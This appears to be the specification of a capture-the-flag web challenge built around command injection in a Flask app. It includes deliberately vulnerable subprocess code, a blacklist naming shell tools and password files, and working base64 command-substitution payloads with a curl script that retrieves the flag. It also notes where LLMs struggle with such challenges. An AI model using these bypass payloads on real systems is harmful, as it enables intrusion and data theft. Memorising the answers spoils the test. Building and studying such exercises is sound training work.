# Command Archaeology - Challenge Specification

## Technical Details

### Challenge Metadata
- **Name:** Command Archaeology
- **Category:** Web Security
- **Subcategory:** Command Injection
- **Difficulty:** Intermediate (Easy-Medium with hints)
- **Estimated Solve Time:** 5-15 minutes for intermediate players, 10-30 minutes for beginners
- **Port:** 8087
- **Flag Format:** `42BCN{c0mm4nd_1nj3ct10n_m4st3r_42}`

### Technology Stack
- **Backend:** Python 3.11 + Flask
- **Frontend:** Vanilla JavaScript + HTML5 + CSS3
- **Container:** Docker + Docker Compose
- **Dependencies:** Flask 3.0.0, Werkzeug 3.0.1

---

## Vulnerability Details

### CVE-Like Description
**CWE-78: Improper Neutralization of Special Elements used in an OS Command**

The application accepts user input for a filename parameter and passes it directly to a system command without proper sanitization. While a blacklist filter is implemented, it can be bypassed using encoding techniques.

### Vulnerable Code
```python
# In app.py, line ~65
cmd = f"file {filename}"
result = subprocess.run(
    cmd,
    shell=True,  # DANGEROUS: Enables command injection
    capture_output=True,
    text=True,
    timeout=2,
    cwd="/app/data"
)
```

### Attack Vector
1. **Input:** Web form field accepting filename
2. **Processing:** Server-side blacklist filter (bypassable)
3. **Execution:** Shell command with `shell=True`
4. **Impact:** Arbitrary command execution within container context

### Blacklist (Insufficient Protection)
```python
BLACKLIST = [
    '&&', '||', ';', '|',  # Command chaining
    'bash', 'sh', '/bin/',  # Shell execution
    '../', '..', '/etc', '/proc',  # Path traversal
    'passwd', 'shadow', 'rm ', 'mv ', 'cp '  # Dangerous commands
]
```

Note: Simplified blacklist that blocks common chaining operators but allows file reading commands.

### Bypass Technique
- **Method:** Bash command substitution
- **Payload Structure:** `legitimate.txt $(cat /path/to/file)`
- **Why it works:** 
  - Command substitution `$(...)` executes commands without using blocked operators
  - File reading commands like `cat` are not in the blacklist
  - The blacklist only blocks command chaining operators, not substitution

---

## Learning Objectives

### Primary Concepts
1. **Command Injection:** Understanding OS command injection vulnerabilities
2. **Input Validation:** Why blacklists are insufficient
3. **Encoding/Obfuscation:** Using base64 to bypass filters
4. **Unix/Bash:** Command substitution and alternative commands

### Secondary Concepts
1. **Web Security:** Server-side validation vs. client-side
2. **Defense in Depth:** Multiple layers of security needed
3. **Least Privilege:** Limiting command execution capabilities
4. **Secure Coding:** Proper use of subprocess module

---

## AI Resistance Features

### Why This Challenge Is Difficult for AI

#### 1. Multi-Step Reasoning Chain
- Identify vulnerability (command injection)
- Recognize blacklist limitation
- Know base64 encoding in bash context
- Find alternative file-reading commands
- Combine all techniques into working payload

**AI Challenge:** LLMs often provide generic solutions that fail against specific blacklists.

#### 2. Context-Specific Knowledge
- Bash here-string syntax (`<<<`) is obscure
- Alternative commands (`tac`, `nl`) require Unix knowledge
- Base64 in shell context (not just Python)
- Understanding command substitution execution order

**AI Challenge:** Generic training data may not cover these specific combinations.

#### 3. No Direct Code Analysis Solution
- Flag is in a file, not hardcoded in source
- Blacklist makes obvious exploits fail
- Source code doesn't reveal the exact bypass method

**AI Challenge:** Can't solve by reading JavaScript or HTML alone.

#### 4. Trial-and-Error Required
- Must test payloads against live server
- Error messages guide but don't give away solution
- Need to iterate and refine approach

**AI Challenge:** LLMs can't interact with live systems to test payloads.

#### 5. Creative Problem-Solving
- Multiple valid solutions exist
- Requires lateral thinking (using `tac` instead of `cat`)
- Encoding strategy must be chosen and applied correctly

**AI Challenge:** Requires creativity beyond pattern matching.

---

## Expected Player Journey

### Phase 1: Discovery (5 minutes)
- Access the web interface
- Read the description
- Test basic inputs (`sample.txt`)
- Observe the behavior

### Phase 2: Exploration (5-10 minutes)
- Try basic command injection attempts
- Encounter blacklist errors
- Read error messages and hints
- Research command injection techniques

### Phase 3: Understanding (5 minutes)
- Realize blacklist can be bypassed
- Learn about base64 encoding
- Understand command substitution
- Find alternative commands to `cat`

### Phase 4: Exploitation (5-10 minutes)
- Craft base64 encoded payload
- Test command substitution syntax
- Refine payload until it works
- Retrieve the flag

### Total Estimated Time: 15-30 minutes

---

## Scoring and Hints

### Hint System
5 progressive hints available through web interface:
1. Understanding vulnerability location
2. Command substitution basics
3. Base64 bypass technique
4. Alternative file-reading commands
5. Complete payload structure

### Scoring Recommendations
- **Full Points:** Solve without hints (100%)
- **Hint 1-2:** Minor deduction (90%)
- **Hint 3-4:** Medium deduction (75%)
- **Hint 5:** Major deduction (50%)
- **With writeup:** Minimal points (25%)

---

## Testing and Validation

### Test Cases

#### Valid Inputs (Should Work)
```
sample.txt
document.txt
image.png
file.dat
```

#### Blocked Inputs (Should Fail)
```
sample.txt; cat flag.txt
sample.txt && cat secret_flag.txt
sample.txt | cat secret_flag.txt
../../../etc/passwd
```

#### Successful Exploits (Should Get Flag)
```
sample.txt $(base64 -d<<<dGFjIC9hcHAvZGF0YS9zZWNyZXRfZmxhZy50eHQ=)
sample.txt $(base64 -d<<<bmwgL2FwcC9kYXRhL3NlY3JldF9mbGFnLnR4dA==)
sample.txt $(base64 -d<<<c3RyaW5ncyAvYXBwL2RhdGEvc2VjcmV0X2ZsYWcudHh0)
```

### Validation Script
```bash
#!/bin/bash
# Test the challenge is working

URL="http://localhost:8087/api/analyze"

echo "Test 1: Valid filename"
curl -s -X POST $URL -H "Content-Type: application/json" \
  -d '{"filename":"sample.txt"}' | grep -q "ASCII text" && echo "✓ Pass" || echo "✗ Fail"

echo "Test 2: Blocked injection"
curl -s -X POST $URL -H "Content-Type: application/json" \
  -d '{"filename":"test; cat flag"}' | grep -q "Forbidden" && echo "✓ Pass" || echo "✗ Fail"

echo "Test 3: Successful exploit"
curl -s -X POST $URL -H "Content-Type: application/json" \
  -d '{"filename":"sample.txt $(base64 -d<<<dGFjIC9hcHAvZGF0YS9zZWNyZXRfZmxhZy50eHQ=)"}' \
  | grep -q "42BCN{" && echo "✓ Pass" || echo "✗ Fail"
```

---

## Deployment Specifications

### Container Configuration
```yaml
Resources:
  - CPU: 0.5 cores
  - Memory: 256MB
  - Disk: 100MB
  - Network: Bridge mode

Security:
  - Read-only filesystem: No (needs /tmp for subprocess)
  - No new privileges: Yes
  - Network isolation: Optional
  - AppArmor/SELinux: Recommended
```

### Environment Variables
```bash
FLASK_ENV=production
PYTHONDONTWRITEBYTECODE=1
PORT=8087  # Configurable via docker-compose
```

### Health Check
```bash
curl -f http://localhost:8087/ || exit 1
```

---

## Security Considerations

### Intentional Vulnerabilities (For CTF)
1. Command injection via `shell=True`
2. Insufficient input validation (blacklist)
3. Trust of user input in system commands

### Unintentional Vulnerabilities (Should Avoid)
- None - Challenge is intentionally vulnerable but contained
- Container isolation prevents system-level compromise
- Timeout prevents DoS
- No sensitive data except the CTF flag

### Production Remediation
```python
# SECURE VERSION - DO NOT USE IN CHALLENGE!
import subprocess
import shlex
from pathlib import Path

def analyze_file_secure(filename):
    # Whitelist validation
    if not filename or not re.match(r'^[a-zA-Z0-9._-]+$', filename):
        raise ValueError("Invalid filename")
    
    # Path validation
    safe_path = Path("/app/data") / filename
    if not safe_path.is_relative_to("/app/data"):
        raise ValueError("Path traversal attempt")
    
    # Use list arguments (no shell)
    result = subprocess.run(
        ["file", str(safe_path)],
        shell=False,  # IMPORTANT
        capture_output=True,
        text=True,
        timeout=2
    )
    
    return result.stdout
```

---

## Related Challenges

### Easier
- Basic command injection without filters
- SQL injection with union-based extraction
- Path traversal challenges

### Similar Difficulty
- XXE (XML External Entity) injection
- Template injection in Jinja2/Twig
- Deserialization attacks

### Harder
- Blind command injection with time-based detection
- Filter bypass with advanced encoding (hex, octal, unicode)
- Polyglot payloads (multi-language injection)

---

## Educational Resources

### Recommended Reading
1. OWASP Testing Guide - Command Injection
2. PortSwigger Web Security Academy - OS Command Injection
3. HackTricks - Command Injection
4. GTFOBins - Unix binaries exploitation

### Practice Platforms
1. HackTheBox - Similar command injection challenges
2. TryHackMe - Web exploitation rooms
3. PentesterLab - Command injection exercises
4. OverTheWire - Bandit (Unix command practice)

### Key Takeaways
After completing this challenge, players should understand:
- How command injection vulnerabilities occur
- Why blacklist filtering is insufficient
- Importance of input validation and sanitization
- Secure coding practices for subprocess calls
- Defense in depth security principles

---

## Changelog

### Version 1.0 (Initial Release)
- Created command injection challenge
- Implemented blacklist filtering
- Added 5-tier hint system
- Created comprehensive documentation
- Tested with Docker deployment

### Future Enhancements (Potential)
- Add difficulty levels (more/less restrictive blacklists)
- Multiple flags for different exploitation techniques
- Logging system for tracking solve methods
- Admin panel showing attempted payloads
- Time-based difficulty scaling

---

## Credits

**Challenge Author:** ALI Team  
**Inspiration:** Real-world command injection CVEs  
**Testing:** CTF Community  
**Framework:** 42BCN CTF Platform  

---

## Contact and Support

For issues, suggestions, or questions:
- Check `hints.md` for progressive hints
- Read `writeup.txt` for complete solution
- Review `README.md` for setup instructions
- Open GitHub issues for technical problems

**Last Updated:** 2025-10-22
